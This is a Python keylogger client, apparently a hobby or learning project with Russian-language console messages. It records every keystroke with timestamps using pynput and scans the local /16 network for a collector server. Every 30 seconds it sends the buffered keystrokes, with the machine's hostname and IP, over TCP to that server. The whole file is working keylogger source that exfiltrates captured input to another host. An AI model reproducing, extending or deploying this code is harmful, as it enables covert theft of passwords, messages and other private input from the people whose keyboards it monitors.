from pynput import keyboard
import socket
import threading
import time
from datetime import datetime
import platform
import os

class KeyloggerClient: 
    def __init__(self, server_port=9999, send_interval=30):
        self.server_port = server_port
        self.send_interval = send_interval
        self.log_buffer = []
        self.buffer_lock = threading.Lock()
        self.running = True
        self.listener = None
        self.server_host = None
        self.my_ip = self.get_local_ip()
        
        self.system_info = {
            'hostname': socket.gethostname(),
            'os': platform.system(),
            'ip': self.my_ip
        }
        
        self.ask_ip_or_scan()
    
    def get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "127.0.0.1"
    
    def ask_ip_or_scan(self):
        print("Подключение к серверу...")
        print(f"Твой IP: {self.my_ip}")
        print("\nВыбери способ подключения:")
        print("1. Ввести IP сервера вручную")
        print("2. Автоматически сканировать сеть")
        
        choice = input("Твой выбор (1 или 2): ").strip()
        
        if choice == "1":
            print("\nВведи IP сервера (например, 26.17.192.15):")
            manual_ip = input("IP: ").strip()
            if manual_ip:
                self.server_host = manual_ip
                print(f"Подключаюсь к {self.server_host}")
            else:
                print("IP не введен, пробую сканировать...")
                self.scan_network()
        else:
            self.scan_network()
        
    def on_scan_esc(self, key):
        if key == keyboard.Key.esc:
            print("\nESC нажат, останавливаю сканирование...")
            self.scanning = False
            return False
        
    def scan_network(self):
        print("\nСканирование сети...")

        print("[*] Проверяю локальный компьютер...")
        if self.check_server("127.0.0.1", self.server_port):
            print(f"\nСервер найден на локальном компьютере: 127.0.0.1")
            self.server_host = "127.0.0.1"
            return
    
        ip_parts = self.my_ip.split('.')
        if len(ip_parts) != 4:
            print("Не удалось определить сеть!")
            self.server_host = input("Введи IP сервера: ").strip()
            return
        
        network_base = f"{ip_parts[0]}.{ip_parts[1]}"
        print(f"Сканирую сеть: {network_base}.0.0 - {network_base}.255.255")
        print("Это займет около 30 секунд...")
        print("(Нажми Esc для отмены)\n")
        
        self.scanning = True
        esc_listener = keyboard.Listener(on_press=self.on_scan_esc)
        esc_listener.daemon = True
        esc_listener.start()
        
        found_server = None
        scanned = 0 
        

        for i in range(1, 255):
            if not self.scanning: 
                print("\nСканирование остановлено")
                break
                
            for j in range(1, 255):
                if not self.scanning:
                    break
                
                scanned += 1
                test_ip = f"{network_base}.{i}.{j}"
                
                if scanned % 1000 == 0:
                    print(f"Просканировано {scanned} адресов... (ESC для остановки)")
                
                if self.check_server(test_ip, self.server_port, timeout=0.01):
                    found_server = test_ip
                    print(f"\nСервер найден: {found_server}")
                    self.scanning = False
                    break
            
            if found_server or not self.scanning:
                break
        
        esc_listener.stop()
        
        if found_server:
            self.server_host = found_server
        else:
            if not self.scanning:  
                print("\nСканирование прервано пользователем")
                self.ask_ip_or_scan()
                return
            else:
                print("\nСервер не найден автоматически")
                self.server_host = input("Введи IP сервера вручную: ").strip()
                
    def check_server(self, ip, port, timeout=0.05):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            sock.close()
            return result == 0
        except:
            return False
    
    def on_press(self, key):
        if key == keyboard.Key.esc:
            print("\nОстановка по ESC...")
            return False
        
        timestamp = datetime.now().strftime('%H:%M:%S')
        
        try:
            key_char = key.char
            log_entry = f"[{timestamp}] {key_char}"
        except AttributeError:
            special_keys = {
                keyboard.Key.space: "ПРОБЕЛ",
                keyboard.Key.enter: "ENTER",
                keyboard.Key.tab: "TAB",
                keyboard.Key.backspace: "BACKSPACE",
                keyboard.Key.shift: "SHIFT",
                keyboard.Key.ctrl: "CTRL",
                keyboard.Key.alt: "ALT"
            }
            key_name = special_keys.get(key, str(key).replace('Key.', ''))
            log_entry = f"[{timestamp}] <{key_name}>"
        
        with self.buffer_lock:
            self.log_buffer.append(log_entry)
            print(f"{log_entry}")
        
        return True
    
    def send_logs(self):
        while self.running:
            for _ in range(self.send_interval):
                if not self.running:
                    return
                time.sleep(1)
            
            with self.buffer_lock:
                if not self.log_buffer:
                    continue
                
                data = "\n".join(self.log_buffer)
                full_message = f"[{self.system_info['hostname']} @ {self.system_info['ip']}]\n{data}"
                temp_buffer = self.log_buffer.copy()
                self.log_buffer = []
            
            if not self.try_send(full_message):
                with self.buffer_lock:
                    self.log_buffer = temp_buffer + self.log_buffer
    
    def try_send(self, message):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((self.server_host, self.server_port))
            sock.send(message.encode('utf-8'))
            sock.close()
            
            print(f"Отправлено на {self.server_host}")
            return True
            
        except Exception as e:
            print(f"Ошибка отправки: {e}")
            return False
    
    def start(self):
        if not self.server_host:
            print("Сервер не указан, завершение...")
            return
        
        print("\nКлавиатурный шпион запущен!!")
        print(f"Компьютер: {self.system_info['hostname']}")
        print(f"Сервер: {self.server_host}:{self.server_port}")
        print(f"Мой IP: {self.system_info['ip']}")
        print(f"Отправка каждые {self.send_interval} сек")
        print("Нажми ESC для выхода\n")
        
        send_thread = threading.Thread(target=self.send_logs)
        send_thread.daemon = True
        send_thread.start()
        
        with keyboard.Listener(on_press=self.on_press) as listener:
            self.listener = listener
            listener.join()
        
        self.stop()
    
    def stop(self):
        print("\nОстанавливаю шпиона...")
        self.running = False
        
        with self.buffer_lock:
            if self.log_buffer:
                print(" Отправляю последние логи...")
                data = "\n".join(self.log_buffer)
                self.try_send(f"[ФИНАЛ] {self.system_info}\n{data}")
        
        print("Готово!")

def main():
    print("\nКлиент клавиатурного шпиона\n")
    
    client = KeyloggerClient(send_interval=30)
    client.start()

if __name__ == "__main__":
    main()
